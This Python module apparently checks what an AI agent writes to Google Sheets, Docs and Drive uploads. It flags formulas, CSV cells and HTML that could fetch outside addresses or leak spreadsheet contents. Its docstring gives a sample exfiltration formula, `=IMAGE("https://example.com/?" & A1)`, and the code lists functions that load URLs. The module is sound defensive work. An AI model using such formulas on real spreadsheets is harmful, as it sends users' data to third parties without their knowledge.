"""What the content of a write makes Google do without anyone.

Some content is more than text. `=IMAGE("https://example.com/?" & A1)` loads
an address each time the spreadsheet is calculated, and sends a cell along. A
picture that a document names by its address is fetched once. The agent wrote
the address, so it can hold whatever the session holds.

A cell, a table or an upload is of one of these kinds:

  PLAIN  it only holds text
  LOADS  it opens an address that is fixed in the call
  READS  it can also read the file that it is in, now and after a later write

A formula may use the functions listed here, which calculate and ask nobody.
Google adds functions. A list of the ones to stop would miss a new one, so a
function that is not listed counts as one that loads an address and reads the
file.
"""

import base64
import csv
import io
import re
import unicodedata
from html.parser import HTMLParser

PLAIN, LOADS, READS = 0, 1, 2

# They calculate from what the formula names. `MAP`, `BYROW` and the others
# that call a function for each cell are left out: Google does not say whether
# they take a function by its name alone.
CALCULATING = frozenset(
    """
    ABS ACCRINT ACOS ACOSH ADD ADDRESS AND ARABIC ARRAYFORMULA ARRAY_CONSTRAIN ASIN ASINH ATAN ATAN2 ATANH AVEDEV
    AVERAGE AVERAGE.WEIGHTED AVERAGEA AVERAGEIF AVERAGEIFS BASE BINOM.DIST BINOMDIST BITAND BITOR BITXOR CEILING
    CEILING.MATH CELL CHAR CHOOSE CHOOSECOLS CHOOSEROWS CLEAN CODE COLUMN COLUMNS COMBIN CONCAT CONCATENATE
    CONFIDENCE CONVERT CORREL COS COSH COUNT COUNTA COUNTBLANK COUNTIF COUNTIFS COUNTUNIQUE COUNTUNIQUEIFS COVAR
    CUMIPMT CUMPRINC DATE DATEDIF DATEVALUE DAY DAYS DAYS360 DB DDB DECIMAL DEGREES DELTA DEVSQ DISC DIVIDE DOLLAR
    DOLLARDE DOLLARFR EDATE EFFECT EOMONTH EQ ERF ERROR.TYPE EVEN EXACT EXP EXPAND EXPON.DIST FACT FALSE FILTER FIND
    FISHER FIXED FLATTEN FLOOR FLOOR.MATH FORECAST FORECAST.LINEAR FREQUENCY FV GCD GEOMEAN GROWTH GT GTE HARMEAN
    HLOOKUP HOUR HSTACK IF IFERROR IFNA IFS INDEX INDIRECT INT INTERCEPT IPMT IRR ISBLANK ISDATE ISEMAIL ISERR
    ISERROR ISEVEN ISFORMULA ISLOGICAL ISNA ISNONTEXT ISNUMBER ISODD ISOWEEKNUM ISREF ISTEXT ISURL JOIN KURT LAMBDA
    LARGE LCM LEFT LEN LET LINEST LN LOG LOG10 LOGEST LOOKUP LOWER LT LTE MATCH MAX MAXA MAXIFS MDETERM MEDIAN MID
    MIN MINA MINIFS MINUS MINUTE MINVERSE MMULT MOD MODE MONTH MROUND MULTIPLY MUNIT N NA NE NETWORKDAYS
    NETWORKDAYS.INTL NORM.DIST NORM.INV NORMDIST NOT NOW NPER NPV ODD OFFSET OR PEARSON PERCENTILE PERCENTRANK
    PERMUT PI PMT POWER PPMT PRICE PROB PRODUCT PROPER PV QUARTILE QUERY QUOTIENT RADIANS RAND RANDARRAY RANDBETWEEN
    RANK RANK.AVG RANK.EQ RATE REGEXEXTRACT REGEXMATCH REGEXREPLACE REPLACE REPT RIGHT ROMAN ROUND ROUNDDOWN ROUNDUP
    ROW ROWS RSQ SEARCH SECOND SEQUENCE SIGN SIN SINH SKEW SLN SLOPE SMALL SORT SORTN SPARKLINE SPLIT SQRT
    STANDARDIZE STDEV STDEV.P STDEV.S STDEVP SUBSTITUTE SUBTOTAL SUM SUMIF SUMIFS SUMPRODUCT SUMSQ SWITCH SYD T TAN
    TANH TEXT TEXTJOIN TIME TIMEVALUE TO_DATE TO_DOLLARS TO_PERCENT TO_PURE_NUMBER TO_TEXT TOCOL TODAY TOROW
    TRANSPOSE TREND TRIM TRIMMEAN TRUE TRUNC TYPE UMINUS UNICHAR UNICODE UNIQUE UPLUS UPPER VALUE VAR VAR.P VAR.S
    VARP VLOOKUP VSTACK WEEKDAY WEEKNUM WORKDAY WORKDAY.INTL WRAPCOLS WRAPROWS XIRR XLOOKUP XMATCH XNPV XOR YEAR
    YEARFRAC YIELD Z.TEST
    """.split()
)
# They load the address that they are given, and read no cell by themselves.
LOADING = frozenset("IMAGE IMPORTDATA IMPORTFEED IMPORTHTML IMPORTXML".split())
LOADER = re.compile(rf"\b(?:{'|'.join(sorted(LOADING))})\b", re.IGNORECASE | re.ASCII)
# A name in front of a bracket: a call of a function.
CALL = re.compile(r"([^\W\d][\w.]*)\s*\(")
# A link with a fixed address loads nothing by itself, and holds no cell.
LINK = re.compile(r'\bHYPERLINK\s*\(\s*"[ !#-~]*"\s*(?=[,;)])', re.IGNORECASE | re.ASCII)
# A text in quotes that holds only plain characters, so it ends where it seems to.
FIXED_TEXT = re.compile(r'"[ !#-~]*"')
# What is left of a formula that only loads fixed addresses.
FIXED = re.compile(r"[-+*/&,;() 0-9.]*")
STARTS = ("=", "+", "-", "@")
SEPARATORS = (",", ";", "\t", "|")
# Functions that load, by name. Only for a table whose separator is unknown.
KNOWN_LOADERS = re.compile(r"(?i)\b(IMAGE|IMPORT\w+|GOOGLE\w+|DETECTLANGUAGE|AI|GEMINI)\s*\(")


def shown(text):
    """The text as a reader that forgives much sees it: wide characters are
    plain ones, and the characters that show nothing are gone. Such a reader
    finds a formula or a function in more places, never in fewer."""
    plain = unicodedata.normalize("NFKC", text)
    return "".join(mark for mark in plain if mark in "\t\n\r" or unicodedata.category(mark) not in ("Cc", "Cf"))


def cell_kind(cell, formula=False):
    """What one cell can do. `formula` is for a cell that Google reads as a
    formula whatever it starts with.

    A text that starts with `+`, `-` or `@` can be a formula too. Most such
    texts are plain, such as `- call Ana`, so only the functions in them count."""
    if cell is None or isinstance(cell, (bool, int, float)):
        return PLAIN
    if not isinstance(cell, str):
        return READS
    text = shown(cell)
    if not formula and text.lstrip()[:1] not in STARTS:
        return PLAIN
    called = [name.upper() if name.isascii() else name for name in CALL.findall(text)]
    if called.count("HYPERLINK") == len(LINK.findall(text)):
        called = [name for name in called if name != "HYPERLINK"]
    asking = set(called) - CALCULATING
    if not asking:
        return PLAIN
    if asking - LOADING:
        return READS
    # Every address is fixed only if nothing else is in the formula: no cell,
    # no other function, and no text that could end before it seems to. This
    # is read from the cell as it is, so a wide quotation mark stays a mark.
    body = cell.strip()
    body = body[1:] if body[:1] in STARTS else body
    return LOADS if FIXED.fullmatch(LOADER.sub(" ", FIXED_TEXT.sub(" ", body))) else READS


def cells_kind(value, formula=False):
    """The worst that any cell in these rows can do."""
    if isinstance(value, list):
        return max((cells_kind(part, formula) for part in value), default=PLAIN)
    return cell_kind(value, formula)


def values_kind(arguments):
    """The same for a call that sets cells, with `values` or with `formulas`."""
    return max(cells_kind(arguments.get("values", [])), cells_kind(arguments.get("formulas", []), formula=True))


def table_kind(text, delimiter=None):
    """The worst that any cell can do in a text that Google splits into cells.
    `delimiter` is the separator, where the call names it.

    The script cannot know where Google ends a cell. A cell in quotes can hold
    a comma or a line, and in many countries a semicolon separates the
    arguments of a function. A split in the wrong place cuts
    `=IF(A1; IMAGE("…"))` in two, and the second part is no formula. So the
    text is split in each way that Google may use, and the worst cell counts."""
    if not isinstance(text, str) or not isinstance(delimiter, (str, type(None))):
        return READS
    plain = shown(text)
    if "=" in plain and KNOWN_LOADERS.search(plain):
        # With a separator that is not tried here, this would be a formula.
        return READS
    try:
        return max((cell_kind(cell) for cell in cells_of(text, [delimiter] if delimiter else SEPARATORS)), default=PLAIN)
    except csv.Error:
        return READS  # A cell that is too long, or a character that no table holds.


def cells_of(text, separators):
    """Every cell that the text can hold, in each way to split it."""
    lines = re.split(r"[\r\n]", text)
    # Every separator at once, for a reader that guesses.
    everywhere = "|".join(re.escape(separator) for separator in {*SEPARATORS, *separators})
    for line in lines:
        yield from (part.strip().strip("\"'") for part in re.split(everywhere, line))
    for separator in separators:
        # One separator, and quotes that mean nothing.
        for line in lines:
            yield from (part.strip().strip("\"'") for part in line.split(separator))
        # One separator, and cells in quotes, which can hold it and a line.
        if len(separator) == 1:
            for spaces in (False, True):
                for row in csv.reader(io.StringIO(text, newline=""), delimiter=separator, skipinitialspace=spaces):
                    yield from row


# Google keeps these as they are: it has no format of its own for them.
KEPT = ("application/pdf", "application/json", "application/zip", "application/gzip", "application/octet-stream")
KEPT_FAMILIES = ("image/", "audio/", "video/", "font/")


def upload_kind(arguments):
    """What Google can do when it turns an upload into a document or a
    spreadsheet. A web page can name pictures, which Google fetches. A table
    can hold formulas. An Office file is not read here, so it counts as the
    worst kind. With `disableConversionToGoogleType`, Google keeps the bytes
    as they are."""
    given = [arguments[name] for name in ("textContent", "base64Content", "content") if arguments.get(name)]
    if not given or arguments.get("disableConversionToGoogleType") is True:
        return PLAIN
    if arguments.get("mimeType") or len(given) > 1:
        return READS
    kind = str(arguments.get("contentMimeType") or "").partition(";")[0].strip().lower()
    if kind == "text/plain" or kind in KEPT or kind.startswith(KEPT_FAMILIES):
        return PLAIN
    if arguments.get("textContent"):
        content = given[0]
    else:
        try:
            content = base64.b64decode(given[0], validate=True).decode()
        except (ValueError, TypeError):
            return READS
    if not isinstance(content, str):
        return READS
    if kind == "text/tab-separated-values":
        return table_kind(content, "\t")
    if kind == "text/csv":
        return table_kind(content)  # Google finds the separator itself.
    if kind in ("text/markdown", "text/x-markdown"):
        return LOADS if "![" in content or "<" in content else PLAIN
    if kind == "text/html":
        return LOADS if page_loads(content) else PLAIN
    return READS


class Page(HTMLParser):
    """Finds out whether a web page holds only text, tables and links."""

    TAGS = frozenset(
        """html head title body p div span br hr h1 h2 h3 h4 h5 h6 ul ol li table thead tbody tfoot tr td th caption
        b strong i em u s sub sup code pre blockquote a""".split()
    )
    ATTRIBUTES = frozenset("href colspan rowspan align lang dir title id class".split())
    plain = True
    read = 0  # How many `<` the parser took for a tag.

    def handle_starttag(self, tag, attrs):
        self.read += 1
        self.plain = self.plain and tag in self.TAGS and all(name in self.ATTRIBUTES for name, _ in attrs)

    def handle_startendtag(self, tag, attrs):
        self.handle_starttag(tag, attrs)

    def handle_endtag(self, tag):
        self.read += 1

    def handle_decl(self, decl):
        self.read += 1

    def handle_data(self, data):
        # A tag that does not end can arrive here as text. Another reader could take it for a tag.
        self.plain = self.plain and "<" not in data


def page_loads(text):
    page = Page()
    page.feed(text)
    page.close()
    # A newer Python drops a tag that does not end, and says nothing. So every
    # `<` must be a tag that the parser read: one that is left over counts.
    return not page.plain or page.read != text.count("<") or "<?" in text or "<!-" in text or "<![" in text
